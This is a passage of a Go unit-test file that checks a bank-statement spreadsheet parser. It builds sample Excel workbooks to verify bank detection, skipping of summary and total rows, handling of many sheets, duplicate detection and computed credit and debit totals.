			_ = f.SetCellValue("Sheet1", "C3", "KTK112")
			_ = f.SetCellValue("Sheet1", "D3", "320.25")
			_ = f.SetCellValue("Sheet1", "E3", "CR")
		})

		parsed, err := DetectAndParseStatement(raw, ParseOptions{Preset: "AUTO"})
		if err != nil {
			t.Fatalf("Kotak parse err: %v", err)
		}
		if parsed.DetectedBank != "KOTAK" || parsed.ValidCount != 2 {
			t.Fatalf("expected KOTAK valid=2, got bank=%s valid=%d", parsed.DetectedBank, parsed.ValidCount)
		}
		if parsed.Rows[0].Type != "TRANSFER" || parsed.Rows[1].Type != "INCOME" {
			t.Fatalf("unexpected Kotak types: %+v", parsed.Rows)
		}
		if parsed.TotalDebitedPaise != 200000 || parsed.TotalCreditPaise != 32025 {
			t.Fatalf("unexpected Kotak totals: debit=%d credit=%d", parsed.TotalDebitedPaise, parsed.TotalCreditPaise)
		}
	})
}

func TestDetectAndParseStatement_ConsolidatedSheetAndRollupTrap(t *testing.T) {
	raw := buildTestXlsx(t, func(f *excelize.File) {
		// Sheet 1: Yearly Analysis consolidated rollup with dates (must be skipped!)
		_ = f.SetSheetName("Sheet1", "Yearly Analysis")
		_ = f.SetCellValue("Yearly Analysis", "A1", "Month")
		_ = f.SetCellValue("Yearly Analysis", "B1", "Total Credit")
		_ = f.SetCellValue("Yearly Analysis", "C1", "Total Debit")
		_ = f.SetCellValue("Yearly Analysis", "A2", "JAN")
		_ = f.SetCellValue("Yearly Analysis", "B2", "50000")
		_ = f.SetCellValue("Yearly Analysis", "C2", "30000")

		// Sheet 2: Dashboard Summary even WITH real dates (must be skipped by consolidated tab filter!)
		_, _ = f.NewSheet("Dashboard Summary")
		_ = f.SetCellValue("Dashboard Summary", "A1", "Date")
		_ = f.SetCellValue("Dashboard Summary", "B1", "Summary")
		_ = f.SetCellValue("Dashboard Summary", "C1", "Amount")
		_ = f.SetCellValue("Dashboard Summary", "A2", "01/12/2026")
		_ = f.SetCellValue("Dashboard Summary", "B2", "Total Yearly Spend")
		_ = f.SetCellValue("Dashboard Summary", "C2", "999999")

		// Add 24 spacer empty sheets so monthly + savings sit beyond sheet #24 (verifies MaxSheetsScanned=48)
		for i := 1; i <= 23; i++ {
			name := fmt.Sprintf("M%02d", i)
			_, _ = f.NewSheet(name)
		}

		// Sheet 26: Dec26 personal transactions with S.NO=1..3, Previous Balance, Savings, Footer Totals
		_, _ = f.NewSheet("Dec26")
		_ = f.SetCellValue("Dec26", "A1", "DECEMBER ACTIVE ACCOUNT")
		_ = f.SetCellValue("Dec26", "A2", "S.NO")
		_ = f.SetCellValue("Dec26", "B2", "Date")
		_ = f.SetCellValue("Dec26", "C2", "Transactions")
		_ = f.SetCellValue("Dec26", "D2", "")
		_ = f.SetCellValue("Dec26", "E2", "Amount")
		_ = f.SetCellValue("Dec26", "A3", "0")
		_ = f.SetCellValue("Dec26", "B3", "11/30/2026")
		_ = f.SetCellValue("Dec26", "C3", "Previous Balance")
		_ = f.SetCellValue("Dec26", "D3", "Credit")
		_ = f.SetCellValue("Dec26", "E3", "38000")
		_ = f.SetCellValue("Dec26", "A4", "1")
		_ = f.SetCellValue("Dec26", "B4", "12/07/2026")
		_ = f.SetCellValue("Dec26", "C4", "Salary")
		_ = f.SetCellValue("Dec26", "D4", "Credit")
		_ = f.SetCellValue("Dec26", "E4", "50367")
		_ = f.SetCellValue("Dec26", "A5", "2")
		_ = f.SetCellValue("Dec26", "B5", "12/04/2026")
		_ = f.SetCellValue("Dec26", "C5", "Food")
		_ = f.SetCellValue("Dec26", "D5", "Debit")
		_ = f.SetCellValue("Dec26", "E5", "525")
		_ = f.SetCellValue("Dec26", "A6", "")
		_ = f.SetCellValue("Dec26", "B6", "12/31/2026")
		_ = f.SetCellValue("Dec26", "C6", "Total Credit")
		_ = f.SetCellValue("Dec26", "D6", "Credit")
		_ = f.SetCellValue("Dec26", "E6", "88367")

		// Sheet 27: SAVINGS26 using "Reason/Name" + Investment + S.NO=1 (colliding S.NO if mapped as ref!)
		_, _ = f.NewSheet("SAVINGS26")
		_ = f.SetCellValue("SAVINGS26", "A1", "S.NO")
		_ = f.SetCellValue("SAVINGS26", "B1", "Date")
		_ = f.SetCellValue("SAVINGS26", "C1", "Reason/Name")
		_ = f.SetCellValue("SAVINGS26", "D1", "")
		_ = f.SetCellValue("SAVINGS26", "E1", "Amount")
		_ = f.SetCellValue("SAVINGS26", "A2", "1")
		_ = f.SetCellValue("SAVINGS26", "B2", "30-Jan-2026")
		_ = f.SetCellValue("SAVINGS26", "C2", "Stocks Groww")
		_ = f.SetCellValue("SAVINGS26", "D2", "Investment")
		_ = f.SetCellValue("SAVINGS26", "E2", "₹40,000.00")
	})

	// Even if caller maps S.NO (col 0) as RefIndex, 1-2 digit serials must NOT falsely collide across tabs!
	refColZero := 0
	parsed, err := DetectAndParseStatement(raw, ParseOptions{
		Preset: "AUTO",
		CustomMapping: &ColumnMapping{
			DateIndex:      1,
			NarrationIndex: 2,
			DebitIndex:     -1,
			CreditIndex:    -1,
			AmountIndex:    func() *int { v := 4; return &v }(),
			DrCrIndex:      func() *int { v := 3; return &v }(),
			RefIndex:       &refColZero,
		},
	})
	if err != nil {
		t.Fatalf("multi-sheet consolidated parse err: %v", err)
	}
	if len(parsed.AvailableSheets) != 2 || parsed.AvailableSheets[0] != "Dec26" || parsed.AvailableSheets[1] != "SAVINGS26" {
		t.Fatalf("expected only [Dec26 SAVINGS26] ignoring summary sheets & handling >24 tabs, got %v", parsed.AvailableSheets)
	}
	// Previous Balance and Total Credit rows must be skipped; Salary + Food + Stocks Groww = 3 valid rows, 0 dups
	if parsed.ValidCount != 3 || parsed.DuplicateCount != 0 {
		t.Fatalf("expected 3 real rows and 0 duplicates, got valid=%d dup=%d rows=%+v", parsed.ValidCount, parsed.DuplicateCount, parsed.Rows)
	}
	if parsed.TotalCreditPaise != 5036700 || parsed.TotalDebitedPaise != 4052500 {
		t.Fatalf("expected credit=5036700 debit=4052500, got credit=%d debit=%d", parsed.TotalCreditPaise, parsed.TotalDebitedPaise)
	}
}
